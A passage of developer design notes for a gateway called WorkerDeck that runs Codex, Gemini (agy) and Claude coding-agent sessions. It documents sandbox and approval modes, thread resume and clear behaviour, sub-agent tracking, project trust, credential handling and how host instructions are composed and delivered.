  asking; the granular approval policy decides whether asking happens (`default`/`acceptEdits` all
  flags on, `bypassPermissions` all flags off). So `default` now escalates a blocked write to a real
  question rather than silently degrading - closest to Claude's `default`, except approving runs the
  command unsandboxed. `acceptEdits` auto-runs in-workspace writes and still asks for what the
  sandbox refuses. `plan`/`dontAsk` are not offered (CLI-only workflows codex can't deliver). Each
  policy is stated twice on the wire: `thread/start` takes `sandbox` (string) + `approvalPolicy`,
  `turn/start` takes `sandboxPolicy` (object) + `approvalPolicy`; keep all four in lockstep.
- **`auto` is a third axis (who reviews), not a fourth sandbox.** It's workspace-write + ask (same
  sandbox/flags as `acceptEdits`) plus `approvalsReviewer: 'auto_review'` on both `thread/start` and
  `turn/start`, routing every approval to codex's risk-assessing subagent instead of the user. The
  reviewer is stated explicitly for every mode (`'user'` for the other three), never omitted,
  because a thread inherits it across turns and a stale `auto_review` would survive a switch back.
  Codex's reviewer is a fixed, OpenAI-prompted subagent with no configuration surface, unlike
  Claude's operator-configurable `auto` classifier (`autoMode.environment`) - same mode name,
  different tunability, say so wherever the mode is explained.
- **Network access is a separate axis from approvals, and `turn/start`'s object-form sandbox policy
  can silently take it away.** Inside workspace-write, `network_access` is off by default and no
  approval policy turns it on: a `git push` under `acceptEdits` fails with `Could not resolve host`
  rather than raising a question. The operator's `[sandbox_workspace_write] network_access = true`
  in `config.toml` is the only supported way to enable it; WorkerDeck must not unset it either.
  `sandboxPolicy` is serde-defaulted field by field, so sending `{type: 'workspaceWrite'}` bare
  resets `networkAccess` to false and `writableRoots` to empty on every turn, silently overriding
  config.toml. The runner reads `config/read { cwd }` once per child and echoes the block back
  verbatim every turn (needed so a between-turns mode switch still takes effect). `read-only` is
  untouched - the setting is scoped to workspace-write. `smoke:codex` pins the `config/read` block's
  four fields.
- **Model/effort overrides persist "for this turn and subsequent turns."** The runner names the
  model and effort explicitly on every `turn/start`, remembering the resolved defaults from the
  `thread/start` response, so `setModel(undefined)` can mean "back to the profile default" again.
- **Resume backfill never `thread/resume`s: it reads `thread/read {includeTurns: true}`** on an
  unloaded thread (works from the rollout on disk, starts nothing). A `thread/resume` restarts an
  active goal by itself (measured 0.166.0), so showing history would start paid work. `turns` is
  populated only by `thread/read` with `includeTurns`, `thread/resume`, `thread/rollback` and
  `thread/fork`; every other Thread-bearing payload carries an empty `turns`. A missing rollout
  answers `-32600 thread not loaded: <id>`: only then does backfill take the resume path, which
  heals it (fresh `thread/start` + notice; no rollout, no goal). Any other read failure is a
  `session_error` notice and no replay, never a resume. Item ids restart per turn on replay
  (`item-1`, ...), so each historical turn gets its own nonce, same as live turns. Replay events are
  stamped `replay: true`; a resume's new-turn `user_message` echo is deferred behind the replay; the
  first send (a deliberate wake) is what `thread/resume`s. Backfill costs no tokens, but does make a
  promptless resume spawn its child eagerly.
- **Codex starts turns by itself** (goal continuations, the turn a resume restarts). A root
  `turn/started` with no unsettled owner gets its own `ActiveTurn` (`#adoptEngineTurn`): status
  `running`, usage, approvals, steer and interrupt like a sent turn, no prompt, no echo, one
  `turn_result`. It finalizes off the turn chain; chain links (`#runTurn`, `#clearNow`) wait for it,
  and a send meanwhile steers into it. An older turn finalizing after a newer one started never
  settles approvals or sets `idle` (`#finishTurn`'s `superseded`). An unsettled owner without an id
  adopts the first root `turn/started` (the wake race: the resume's restarted turn; a `turn/start`
  during a goal turn joins that turn and returns its id).
- **Goals (`thread/goal/*`, fixtures in `core/test/fixtures/goals/codex-0.166.0/`).** Setting a goal on
  an idle thread starts a turn by itself (owned as above). The notification is the truth: it can
  arrive before or after the RPC response, and a response that a newer notification overtook is not
  applied (`#goalMutation`), so one change is one `goal_changed`. Notifications carry no origin:
  provenance is ours (a set in flight stamps its `setBy`, the same goal keeps its setter, anything
  else is the codex model's own `create_goal` = the agent). Only the root thread's goal counts.
  Every path that must not start work avoids `thread/resume`: a pause or clear on an unloaded
  thread goes to the RPC as is (scratch connection when asleep), hydration is `thread/goal/get`;
  set and resume-goal wake the engine like a send. Stop (`interrupt`), explicit `sleep()` and a cut
  pause an active goal first (an interrupted goal stays active and the next resume restarts it; a
  cut's old thread stays loaded and its continuation would look like a sub-agent). A passive
  attach (`startAsleep`) never pauses. A `null` config tombstone hides an engine goal unless it is
  active (real work the engine would run). Codex goal usage ticks ~1/s during a turn: they emit
  `goal_changed` without a notice.
- **`thread/list` answers `GET /sdk-sessions` for codex**: one short-lived child per request, closed
  before responding (`adapter.ts`). Page-size param is `limit` (not `pageSize`), `cursor` continues,
  `sortKey: 'updated_at'` matches `lastModified` ordering, timestamps are epoch seconds (protocol
  wants ms), and the `cwd` filter is an exact path match accepting an array - pass both the spelled
  and realpath'd forms, or macOS `/tmp` dirs silently miss `/private/tmp` threads. The resume id is
  the row's `id`; the row's separate `sessionId` field is NOT what `thread/resume` takes.
  `ephemeral` rows are dropped (never materialized: nothing to resume). `?profile=` picks whose
  store to list; absent, exactly-one-profile servers resolve implicitly and multi-profile servers
  keep the legacy claude-store answer.
- **A dead child is a failed turn, not a failed session.** Once a turn has reached codex the thread
  lives on disk in `CODEX_HOME`, so the runner drops the connection, fails the in-flight turn with
  the exit + stderr tail, and the next message spawns a fresh child that resumes the same thread id;
  a thread no turn ever reached is started over instead (next bullet). `turn/completed(status:
  failed)` and a rejected `turn/start` land the same way. Codex has no instructions surface
  (`session.instructions` on a codex profile is refused at startup; codex reads the cwd's
  AGENTS.md), no per-server MCP actions (`/mcp/:name` 501s), and image +
  text attachments only (images as `localImage` host temp-file paths, text inlined; a PDF has no
  representation and 415s).
- **Per-session MCP servers ride `thread/start`'s `config.mcp_servers` override** (and
  `thread/resume`'s, so a reconnect or dormant wake re-declares them). Measured on 0.158 and
  0.162.1: the override is per thread (two threads in one child each see only their own servers),
  merges with `CODEX_HOME/config.toml`, and stdio + streamable HTTP work; there is no SSE
  transport, so a codex create with `type: 'sse'` is refused, as is a server name outside
  `[A-Za-z0-9_-]` (codex starts one with a space but lists no tools for it). Tool filters map
  faithfully: an `allowedTools` `mcp__s__t` becomes `tools.t.approval_mode: 'approve'` (a bare
  `mcp__s`: `default_tools_approval_mode`), which is what claude's "auto-allow, still visible"
  means (paid smoke: no `CodexMcpElicitation` with it, one without); `disallowedTools` becomes
  `disabled_tools`, or drops/`enabled: false` for a whole server. Non-MCP names are refused at
  create (`EngineCapabilities.toolFilters: 'mcp'`). **A filter-only entry for a server codex does
  not know fails `thread/start` with "invalid transport"**, so for filters naming a server the
  request does not declare, the runner first asks `mcpServerStatus/list {}` which config.toml
  servers exist and drops the rest. `/sessions/:id/mcp` passes `threadId` once the thread is open,
  else the override servers are missing; before that the declared ones list as `pending`.
- **`thread/start` materializes nothing; the rollout is written on the first turn.** Measured
  against the operator's binary on 2026-09-21: `thread/start` answers with an id at once, but
  `$CODEX_HOME/sessions/` gets no file until a turn runs, and `thread/resume` on such an id from
  another connection fails with `-32600 no rollout found for thread id <id>` (the row `thread/list`
  would report as `ephemeral`). So the runner treats a thread id as resumable only once
  `turn/started` or `turn/completed` has been heard on the root thread, or the runner was built from
  `config.resume`. Until then `info().sdkSessionId`, the `sdkSessionId` getter and
  `conversation_reset.sdkSessionId` all report nothing (`#resumableThreadId` in `runner.ts`; the
  private `#sdkSessionId` still holds the live id for `turn/start`, steering, interrupts and
  `#isRootThread`), which is what keeps the parking service from persisting a ghost
  (`#rememberDormant` reads `info()`), and an in-process reconnect after a dead child does
  `thread/start` rather than resume. Consequence: a new codex session, or one just cleared, has a
  dormant record **without** `sdkSessionId` until its first turn has started; a restart in that window
  keeps the row and wakes it into a fresh thread. Before this rule the record could name a
  ghost, and every turn of the woken session then failed in ~30ms with that error, forever, because
  nothing cleared the dead id. Whether an interrupted or failed first turn leaves a rollout behind is
  unverified; `turn/started` is taken as the earliest point codex can have recorded the input, and
  the next bullet covers the case where it did not.
- **A resume whose rollout is gone heals into a fresh thread, with a notice.** `#ensureThread`
  matches exactly a `JsonRpcError` with code `-32600` and a message starting `no rollout found for
  thread id` (any other rejection still fails the turn, and never starts a thread behind the user),
  repeats `thread/start` with the same options (`dynamicTools` included), adopts the new id as
  unmaterialized, and emits one `session_error` naming the lost thread. The runner's own log stays,
  but a dormant wake has nothing to backfill, so on that path the transcript is empty too, which is
  why the notice says the model begins without the earlier conversation and claims nothing about
  the UI. The stale record is re-written only at the next turn's `status_changed`: a rebuilt runner
  is not in the manager's `#remembered` set, so an id-less `info()` deletes nothing, and a second
  restart before that turn wakes the ghost again and heals again, one more notice, no data lost.
  Pinned by the thread materialization cases in `core/test/codex-resume.test.ts`.
- **An unmapped `ThreadItem` is invisible, not merely unstyled.** Unknown item types fall to the
  `sdk_event` `codex.<type>` channel, which no UI renders. When codex adds an item type, extend the
  union (`codex app-server generate-json-schema --out <dir>` or `generate-ts` dumps the
  authoritative list). `pnpm smoke:codex --canary` pins the union: fails on a variant new since
  0.146.0, warns on one merely unmapped, free (local dump, no network/auth). Reports 7/19 unmapped
  on 0.151.0: `hookPrompt`, `functionCallOutput`, `plan`, `dynamicToolCall`, `sleep`,
  `enteredReviewMode`, `exitedReviewMode`. Mapping every variant isn't the goal; knowing about each
  one is - the KNOWN set carries a note per deliberately-unmapped variant.
- **A generated image is a host path, never bytes.** `imageGeneration.savedPath` is absolute on the
  host, by default under `$CODEX_HOME/generated_images/`, or in the workspace when the model was
  told the asset belongs to the project. The runner puts it in the tool card's input (a field, not
  prose), and a client renders it by reading back through `/fs/read` - only when the path is under
  an allowed root and within `hostFiles.maxFileBytes` (1 MiB default, a full-size generated PNG
  exceeds it); otherwise the card names the path. An operator who wants previews must declare
  `hostFiles.roots` (restating the cwd roots plus `$CODEX_HOME/generated_images`) and raise
  `maxFileBytes`; `examples/dev-server.config.mjs` does this. Grant the drawer, never `~/.codex`
  (same directory holds `auth.json`). The item's `result` is an undocumented free-form string,
  length-capped before it reaches the event log; base64 never goes on the wire.
- **A sub-agent is a separate thread on the same connection; `threadId` is the only signal.** We
  never send `multiAgentMode`, but an operator's config can enable it (default posture
  `explicitRequestOnly`). A spawned agent announces itself as a `subAgentActivity` item on the root
  thread (`{id, kind, agentThreadId, agentPath}`, `kind` in
  `started|interacted|interrupted|completed`). Codex sends no `tool_use` for a spawn, so the runner
  authors the anchor call itself as `CODEX_AGENT_TOOL`. Thereafter the child's items, deltas, token
  usage and turn lifecycle arrive on the same JSON-RPC connection, distinguished only by `threadId`.
  - **Thread-scoped notifications must be read off the root thread only.** `turn/started`,
    `turn/completed` and `thread/tokenUsage/updated` are per-thread facts; a child's
    `turn/completed` can arrive while the root turn is still running. `THREAD_SCOPED_NOTIFICATIONS`
    in `runner.ts` (`turn/started`, `turn/completed`, `thread/tokenUsage/updated`,
    `turn/plan/updated`) gates this against `#isRootThread`.
  - **A `subAgentActivity` item names the *counterpart* of the interaction, and the counterpart can
    be this session's own thread.** A sub-agent messaging the root back produces
    `{kind: 'interacted', agentThreadId: <the root thread>, agentPath: '/root'}` (measured in real
    rollouts, where `/root` is the main thread and `/root/<name>` an agent). The handler keys on the
    item's `agentThreadId`, not on `agentFor` (`codex/items.ts`), so without a guard the session opened an agent for
    itself and `agentName('/root')` published it as a sub-agent called **root**. The root is not an
    agent of itself: the item is dropped when `agentThreadId` is `#sdkSessionId`.
  - **Items and deltas are deliberately not filtered** - a sub-agent's work belongs in the
    transcript, attributed by `threadId`.
  - **A child's items resolve through the agent's own `ItemScope`, never the root turn.** Agents
    outlive root turns by design, so the root's `#activeTurn` cannot be the gate: each `CodexAgent`
    carries its own nonce (its anchor id), tool-use latch and reasoning section index, and
    `itemContext` (`codex/items.ts`) picks the agent's scope when `threadId` names one. Between root turns the root
    thread is heard for `subAgentActivity` only (a settle or a relabel); every other root item with
    no turn is still dropped. Pinned by the outlives-the-turn test in `core/test/codex-subagents.test.ts`.
- **`WORKERDECK_CODEX_TRACE=<file>`** (`CODEX_TRACE_ENV` in `jsonrpc.ts`) dumps raw inbound
  app-server traffic (notifications and server->client requests, JSONL, appended). Off unless set,
  and deliberately skips `account/*` and `login*` - the one place this protocol can carry a masked
  credential fragment.
- **The app-server has no slash-command surface at all**: no command-listing RPC exists, codex's own
  `/model`, `/approvals` etc. are TUI-local. `slashCommands: false` is correct; a composer must hide
  the `/` popover. (`skills/list` does exist, so surfacing skills is a real possibility.)
- **A clear is a fresh thread on the same session** - codex has no reset RPC. `thread/compact/start`
  summarises and continues, `thread/fork` makes a second thread, `thread/goal/clear` is unrelated;
  none of them are a clear. `clearContext()` drops `#sdkSessionId`, sets `#threadLoaded = false`,
  and lets `#ensureThread()` do `thread/start` instead of `thread/resume` (the dead-child path minus
  the resume).
  - **It rides the turn chain**, which serialises everything touching `#ensureThread` (`#runTurn`
    and the resume backfill, which is a chain link and not a turn). A guard on `#activeTurn` alone
    is not equivalent: a `clear_context` arriving mid-backfill can race a concurrent `thread/start`,
    either replaying the cleared conversation above the reset or losing the backfill outright, or -
    with two `thread/start`s in flight - wedging the chain so the turn never settles. One entry
    point, on the chain, for both callers. It must NOT wipe `#queue`: messages queued before the
    clear link runs have already executed; whatever is left was typed after and belongs to the new
    conversation.
  - **The new thread id is adopted before `conversation_reset` is emitted** whenever a child is
    already up (an eager `thread/start`, no tokens/model call), but it is not reported until the
    next turn materializes it: `conversation_reset.sdkSessionId` is undefined and the reset's
    dormant re-save drops the engine id from the record rather than naming a ghost (the Claude engine's
    `new_conversation_id` is resumable at once; a codex thread is not until it has run a turn). The
    fallible step goes first and rolls back on failure (restores the old id and its materialized
    flag) - a half-clear is the worst outcome.
  - **With or without a live child, the session sits with no reported `sdkSessionId` until its next
    turn** (no child: nothing to adopt; live child: the fresh thread has no rollout yet). The
    parking service re-saves the dormant record without an `sdkSessionId` (`#rememberDormant` in
    `packages/server/src/services/parking.ts`) rather than let a restart wake the session into the
    transcript the user just cleared; such a record wakes into a fresh thread.
  - **The context reading is retired and cannot be re-polled** (unlike Claude). Codex's only source,
    `thread/tokenUsage/updated`, arrives during a turn, so there's no reading until the next turn
    runs - render nothing, never 0%.
  - **Sub-agents are `forget()`-ten, not `sweep()`-ed.** Sweep settles running agents as failed and
    keeps the rows (right when the process dies - anchor cards are still in the transcript). A clear
    removes the anchors along with the transcript, so a surviving row would publish a `toolUseId`
    resolving to nothing. But an agent outlives the root turn by design, and a clear neither
    interrupts it nor drops the child, so its traffic keeps arriving. `#clearedThreads` remembers
    cleared thread ids for the session's life and drops their notifications (including pending
    approvals, unanswerable against a transcript the user can no longer see).
- **`/clear` typed into a codex composer is intercepted by the runner**, the same call the
  clear-context capability makes (one entry point). Without the intercept the string would go to the
  model as an ordinary prompt and get an ordinary answer - no error, which is worse than an error.
  The intercept is narrow (bare word after trimming, no attachments; "explain what /clear does" is a
  prompt). A clear sent while a turn is running queues behind it rather than cutting the turn short.
- **The cleared thread is not deleted.** It stays in `CODEX_HOME` and stays resumable from `GET
  /sdk-sessions` - worth saying in any UI copy, since "clear" reads as "gone."
- **The context reading cannot witness a clear; only asking the model can.** A fresh codex thread
  already reads ~14k tokens before anyone types (system prompt, tool schemas, skill list), so two
  small turns either side of a clear both read near that floor and a smaller number is
  indistinguishable from noise. `pnpm smoke:codex --clear` proves the reset by asking the model for
  something it was told pre-clear and watching it fail, reporting the reading rather than asserting
  it.
- **A project's `.codex/config.toml` is read only if that project is trusted, and in a read-only
  sandbox codex cannot ask - it silently reads nothing.** Trust is a `[projects."/abs/path"]
  trust_level = "trusted"` entry in `$CODEX_HOME/config.toml`; the vanilla TUI prompts and writes
  it, `codex app-server` has no prompt. A session on a project nobody opened in a terminal ignores
  its `.codex/config.toml` (MCP servers, model pins, all of it) with no error.
  - **The gate is sandbox-scoped.** Only `read-only` (WorkerDeck's `default` mode) leaves the
    project untrusted. A `thread/start` under workspace-write or danger-full-access (`acceptEdits`,
    `auto`, `bypassPermissions`) writes `trust_level = "trusted"` into the operator's own
    config.toml and then loads the project config - codex writes trust entries on our behalf there
    even though WorkerDeck itself never does. A notice is shown only in `default` mode
    (`#warnUntrustedProject`), since it would be false in the wider modes. A mid-session widen does
    not heal an already-started thread.
  - **Discovery and trust are per-layer, not "walk up forever."** The layer chain is the cwd and its
    ancestors up to and including the nearest directory containing `.git` (with no git anywhere, the
    cwd alone); every layer's `.codex/config.toml` loads. Trust is decided per layer: an exact entry
    for that layer wins (an explicit `"untrusted"` beats inherited trust), otherwise it inherits
    only from the chain's git root's entry. A trusted mid-chain directory does not trust its
    children; a nested repo isn't covered by the outer repo's entry; a linked worktree inherits from
    its main repository via the `.git` file's `gitdir:`. `trust_level` accepts exactly
    `trusted`/`untrusted`; anything else fails codex's bootstrap.
  - **Canonicalize both sides.** macOS `/tmp` symlinks to `/private/tmp`; codex canonicalizes the
    cwd before matching, so a hand-rolled comparison against a non-canonical entry misreports a
    trusted project as untrusted.
  - Not the gate, despite looking like it: codex version, whether the directory is a git repo
    (shapes the layer chain, doesn't gate it), and spawn cwd (`process.ts` deliberately passes none
    - codex resolves project config from the thread's cwd).
  - `engines/codex/trust.ts` implements the match and emits the notice as a `session_error` at
    session start; its parser refuses anything it can't read with certainty (multi-line strings,
    inline-table `projects`, array-of-tables, conflicting duplicates) because a false notice is
    worse than a missed one. WorkerDeck never writes the trust entry itself - doing so on the
    operator's behalf sits against the codex auth red lines in `AGENTS.md`.
- **`SubagentInfo.toolUseId` keeps its documented meaning on codex.** The spawn signal is the
  `subAgentActivity` item, whose own `id` is the model's `spawn_agent` call id (a genuine tool-use
  id); the runner authors the anchor `tool_use` itself and keys every event of the agent's thread to
  it (`engines/codex/subagents.ts`).
- **The sub-agent tracker keys by thread id but publishes a tool-use id - don't confuse the two.**
  Unlike the claude tracker (which infers spawns from tool names and result-text sniffing),
  `subAgentActivity {kind: 'started'}` positively announces an agent, names it (`agentPath`), keys
  it (`agentThreadId`), and hands over the model's own `spawn_agent` call id. So the map is keyed by
  thread id while publishing a tool-use id: `parentToolUseId` on nested events must equal the anchor
  `tool_use`'s id for `subagentItems` to reassemble the sidechain. A record survives the runner's
  turns (agents outlive the root turn by design); `sweep()` ends them all when the app-server child
  dies or the session closes. The settled tail is bounded by `SUBAGENT_HISTORY`
  (`packages/core/src/engines/codex/subagents.ts`), enforced once per agent at settle time, not at
  `list()` time; running records are never capped.
- **An agent settles on its `subAgentActivity {kind: 'completed'}` item, not only on its thread's
  `turn/completed`.** The kind enum is `started`/`interacted`/`interrupted`/`completed`
  (schema-verified against 0.153.4, 0.155.1 and 0.158.0). `turn/completed` on a thread we never subscribed to
  is not guaranteed to arrive, which used to leave the record `running` forever. Both paths now
  settle and `settle()` is first-wins: the thread's `turn/completed` supplies the richer report when
  it arrives first, the item-only path closes the row with an empty result (the item carries no
  text). Pinned by the two ordering tests in `core/test/codex-subagents.test.ts`.
- **An unannounced non-root thread still gets an agent record.** `agentFor` (`codex/items.ts`) mints one for any
  thread emitting items on the connection (codex runs threads of its own for review/compact, and a
  `subAgentActivity` could in principle be missed) - the claude tracker's nested-event fallback on a
  stronger signal. The minted record is label-less with its anchor `tool_use` authored on the spot,
  since an attributed event whose `parentToolUseId` matches no top-level call renders inline instead
  of as a frame; a late `started` edge fills the name in.

## Gemini engine (the Antigravity CLI, `agy`, over ACP)

- **The engine spawns the official `agy acp`** and speaks ACP v1 (JSON-RPC 2.0 over stdio, every
  frame stamped `"jsonrpc":"2.0"`, unlike codex). The ACP layer in `engines/acp/` is generic; what
  is agy's lives in `GEMINI_DIALECT` (`engines/gemini/dialect.ts`).
- **Instructions travel only in `_meta.antigravity.systemPrompt.append`** on `session/new`,
  `session/resume` and `session/load`. The standard ACP `systemPrompt` field and a bare string are
  accepted and silently ignored (measured on 1.5.16, fixture `system-prompt.ndjson`).
- **A resumed or loaded session comes back on agy's default model** (`gemini-3.1-pro`, thinking
  `low`, mode `default`), so the runner sends model, `thought_level` and `mode` again after every
  open whenever the reported value differs.
- **A prompt sent mid-turn steers it:** the running `session/prompt` resolves at once with
  `end_turn` and no usage, and the new one carries the rest of the turn. The turn settles on the
  prompt sent last.
- **Text chunks carry no message id** and interleave with tool calls: text and thinking land as an
  assistant message at each `tool_call` and at turn end. agy repeats the whole call in every
  `tool_call_update`; the card is emitted once and its result once.
- **`session/load` replays the conversation before its response** (user, thought, message chunks,
  tool calls already `completed`); `session/resume` replays nothing. Missing ids: load answers
  `-32002`, resume `-32603 Failed to read session`; the runner starts a new session with a notice.
- **Auth:** a profile's `geminiHome` holds a 0600 `gemini-api-key` file. The child gets it as
  `GEMINI_API_KEY` and the runner calls `authenticate {methodId: 'gemini-api-key'}`; inherited
  `GEMINI_API_KEY`/`GOOGLE_API_KEY` are dropped so a profile bills only its own key. agy accepts any
  key at `authenticate`; a bad one fails on the first prompt. Without a key file the profile runs on
  agy's cached Google login. Never pass `--override_user_agent_name`. The key is written by hand or by
  `PUT /v1/profiles/:name/gemini-key` (`AccountService.setGeminiKey`, same guard as a Claude connect: managed
  profile, home inside `allowedConfigDirRoots`, `canManageProfiles` or `canConnect`); `DELETE` removes it.
  The route answers the profile, never the key; VS Code and the dashboard both offer it.
- **Google Cloud sign-in is the only one that offers Auto.** A profile with `gcpProject` (and optional
  `gcpLocation`, default `global`) runs agy with `AGY_ADC_AUTH=1`, `GOOGLE_CLOUD_PROJECT` and
  `GOOGLE_CLOUD_LOCATION` and authenticates with `agent-platform`; agy reads the gateway user's gcloud
  Application Default Credentials and bills Vertex AI on that project (Vertex AI API enabled). agy then
  advertises `auto` among its modes; on a `gemini_api_key` sign-in `session/set_mode auto` answers "Auto
  mode is not available: it needs the OS terminal sandbox and may not be rolled out to you yet", whatever
  `--sandbox` says, so `offeredCapabilities` drops `auto` from every other Gemini profile and session.
- **A managed profile's missing home is created** (0700) on save, for every engine, only after
  `configDirGuard` accepted the path, so it never makes a directory outside the roots.
- **`--app-data-dir` must be relative** (agy resolves it under `~/.gemini/` and refuses an absolute
  path); a profile's store is `antigravity-wd-<basename of geminiHome>`.
- **The gateway tools reach agy as an MCP server.** ACP has no client-defined tools, so each `AcpRunner`
  serves them from its own loopback Streamable HTTP server (`acp/tool-server.ts`: random path plus the same
  bearer token, JSON replies only), declared as `workerdeck` on every `session/new|resume|load` beside the
  request's own `mcpServers` (one named `workerdeck` is dropped). No `--process-per-session` needed (agy 1.5.16).
  agy calls them `mcp_workerdeck_<tool>`, drawn under the bare name, and asks Allow/Deny for each: the runner
  answers allow itself, except a shell write that needs the card, which is raised on that ask (the row agy drew);
  a write agy did not ask about raises the card in `tools/call`. agy's completed update carries no output for an
  MCP tool, so the result text is the gateway's own.
- **`gcpLocation`:** Neon answers on `global` and the multi-regions `us` and `eu`; a single region
  (`us-central1`, `europe-west4`) is a 404. The 403 "Access requires an eligible paid billing account in a
  supported region" flapped on all three for the same project within minutes (2026-12-02), so it is not ours.
- **Not wired yet:** archive reads (`history-reader` answers missing for agy), Gemini pricing.

## Engine adapters & capability records

- **`checkAvailability` and `listSessions` take the profile's complete session environment, never
  a delta.** `AvailabilityTracker` passes `sessionEnvFor(profile)`, the same assembly the real
  create path produces. A delta is a plausible-looking, broken optimization: codex replaces its
  child env wholesale, so a delta strands `HOME`, `PATH` and the auth chain.
- One engine = one `EngineAdapter` in `core/src/engines/` (capabilities, shipped catalog,
  availability probe, runner factory), looked up via `getEngineAdapter`. The invariant: (a)
  `server` imports no model SDK, (b) the gateway process holds no credential material, (c) provider
  credential resolution stays in host code. Codex resolves its own auth from the session env, same
  as claude.
- **`JobQueue.submit` deliberately does not validate `cwd`, and must not start.** Whether a session
  needs one is `EngineCapabilities.hostCwd`, resolved at the door by the session factory's
  `checkCwd`. A second copy of the rule inside the queue would refuse the filesystem-less provider
  engine outright.
- `ProfileEngine` stays a closed union on purpose, but adding a member is additive, not a
  `PROTOCOL_VERSION` bump (verified when the Gemini engine landed): TS clients read the server-stamped
  `capabilities` before `ENGINE_CAPABILITIES[engine]`, the Rust core decodes an unknown engine as
  `Unknown`, and `peers.ts` drops an unknown engine from a relayed origin.
- The capability record is dual-sourced: `ENGINE_CAPABILITIES` in protocol (browser-safe default)
  and the server-stamped `ProfileInfo.capabilities`/`SessionInfo.capabilities` (wire truth, wins
  when both exist). A conformance test pins the adapters to the protocol record by identity.
- Catalogs are versioned with releases; the release checklist re-runs each catalog's extraction and
  diffs. Availability probing is gated on `checkCredentials` (an `AvailabilityTrackerOptions`
  field, confirmed in `server/src/services/availability.ts`), cached ~60s, refreshed lazily on
  `GET /profiles`, and display-only by default: create against an unavailable profile still
  proceeds and fails with the engine's own error. `requireAvailableProfile` 503s the create with
  the probe's reason instead, but refuses only on a definite `false`; unprobed stays allowed. The
  `engines` server option overrides adapters for tests only, not an extension point.
- `createEngineRunner` may return a promise, so per-session assembly (an MCP connect, a credential
  lookup) can be awaited there, disposed via `AiSdkRunnerConfig.onClose`; a rejection fails the
  create.
- **A client renders from the record, never from the engine name.** `TranscriptState.capabilities`
  is always populated (wire copy from the attach snapshot, else the protocol default), which lets
  one `SessionPanel` be correct for all three engines. Gating the model picker on the `capabilities`
  event alone breaks codex (which never sends one); the catalog on `ProfileInfo.models` is the
  fallback that fixes it.
- **A catalog row's `value` is an alias; a session reports a resolved id.** Rows read `opus`,
  `sonnet`, `haiku`; a running session reports `claude-opus-5-5`. Match through
  `ModelOption.resolvedModel` (authoritative when present, including when it disagrees: two rows of
  one family can differ only there, e.g. `claude-fable-5-1` beside `claude-fable-5`), falling back
  to the family token for a server too old to send it. The match rule is written once per client
  (`ModelSelect.optionMatches` in TS, `vm::model_menu::model_matches` in the Rust core the native apps
  share) and the two must stay identical.

- **Engine knowledge the gateway needs goes through an adapter hook or a capability, never an
  engine-name branch.** `EngineAdapter.sessionEnv(profile, base)` is how the claude adapter pins
  `CLAUDE_CONFIG_DIR` (codex pins `CODEX_HOME` inside its own `createRunner`, so it declares no
  hook); the session factory applies it after the host's `buildRunnerConfig` and keeps an unset
  `env` unset when the hook hands `base` back. Fork support is `EngineCapabilities.forkSession`, not
  `engine !== 'claude'`. A test that overrides an adapter through the `engines` option replaces the
  hook with it: spread the real adapter (`{ ...getEngineAdapter('claude'), createRunner }`) or the
  override loses the pin.
- **All three runners share one lifecycle, `RunnerCore` (`core/src/lib/runner-core.ts`), held by
  their common base `EngineRunner` (`core/src/lib/engine-runner.ts`).** It owns the event log and seq, the subscriber fan-out, the status machine (deduped
  on the `(status, detail)` pair, never leaving `closed`/`failed`), the close/fail protocol and the
  pending approvals, which ride `PendingRequestRegistry`. What differs per engine is a hook, not a
  copy: `prepare` (codex marks history replay), `observe` and `settled` (claude's subagent tracker
  before the fan-out, its checklist emit after it), `holdStatus` (claude's idle held while
  compacting), and each approval's `respond`/`after` pair. `close()` denies every pending approval
  (`resolvedBy: 'policy'`, `'Session closed'`) *before* the runner's teardown and before
  `session_closed`, in every engine; the provider engine used to drop them silently. The one
  exception is the claude runner's own end-of-stream close, which leaves approvals alone as it
  always has. An approval deadline resolves `resolvedBy: 'timeout'` everywhere (the provider engine
  reported `'client'`). The "questions are disabled" deny text is one constant,
  `QUESTIONS_DISABLED_MESSAGE`, for claude and codex.

## Host instructions (the `instructions` seam)

- **`instructions` is host authority and never rides the wire.** `CreateSessionRequest` has no
  such field and both create doors refuse the name outright (§Server, profiles & auth). A host
  sets it from `buildRunnerConfig`; a provider host may also set a static default through
  `createProviderRunner`; a profile sets the deployment-wide part as
  `ProfileSessionDefaults.instructions`. Host-only is not caution, it is the shape of the thing:
  the text is model-visible and transcript-invisible at once, so a client that could set it would
  reprogram a session anyone else later attaches to with nothing in the log to show for it.
- **It resolves once, in the runner constructor, after the id exists.** The type is
  `string | ((context: { sessionId, cwd?, profile? }) => string)`. The function form is there
  because the instruction worth sending usually names the session it is in (`--session <id>`), and
  the WorkerDeck runner id is assigned by the constructor, long after `buildRunnerConfig` ran. It
  resolves to a string once per runner, so nothing re-renders mid-session. Name the **runner** id,
  never `sdkSessionId`: codex's thread id changes on every clear.
- **Composition is profile, then host default, then per-session, joined by a blank line**, done in
  exactly one place per engine - the claude and codex adapters, and `createEngineSession` for the
  provider. Compose again downstream and the profile text appears twice.
- **Delivery differs per engine and each one is load-bearing.** Claude takes
  `systemPrompt: { type: 'preset', preset: 'claude_code', append }`, which keeps the Claude Code
  preset and appends to it rather than replacing it; a config that also carries
  `extraOptions.systemPrompt` throws in the constructor instead of picking a winner. Codex takes
  `developerInstructions` on the thread options that feed both `thread/start` and `thread/resume`.
  The provider engine passes it as the agent's `instructions`, re-read every turn.
- **It survives the three things that end a context without ending the session.** Claude's
  `/clear` is an in-band message on the same `query`, so the options, and the append with them, are
  untouched, and compaction is the same. Codex's clear sets `#threadLoaded = false` and the next
  connect rebuilds the same options object, so the fresh thread carries the instructions; resume
  takes that same path. The provider's clear empties the message list, and the instructions were
  never in it.
- **The text is never persisted.** `instructions` is not on the durable-config allowlist
  (`toDurableRecord`), so it never reaches the durable record, like `env` and `extraOptions`. A dormant wake re-runs `buildRunnerConfig` against
  the stored config under the preserved id, so the host re-derives the same text: **`meta` is the
  durable public input, the instruction is the derived output.** A host that composes from state it
  did not put in `meta` loses it across a restart, and that is the trade, not an oversight - the
  parked record is plain JSON on disk and instructions routinely carry internal URLs.
- **`EngineCapabilities.systemInstructions` is absent-means-true**, the `hostCwd` precedent.
  `buildRunner` throws when a config carries instructions and the engine's record says `false`,
  because an engine that silently dropped them would be indistinguishable from one that delivered
  them.
- **codex declares `developerInstructions` for real, verified at 0.155.1, 0.158.0 and 0.162.1.** Acceptance alone proves
  nothing on this app-server, which ignores unknown `thread/start` fields rather than refusing them
  (the same trap as `dynamicTools`), so `pnpm smoke:codex --canary` sends a numeric value as well:
  the refusal is what proves the field is in the schema. The peer range still
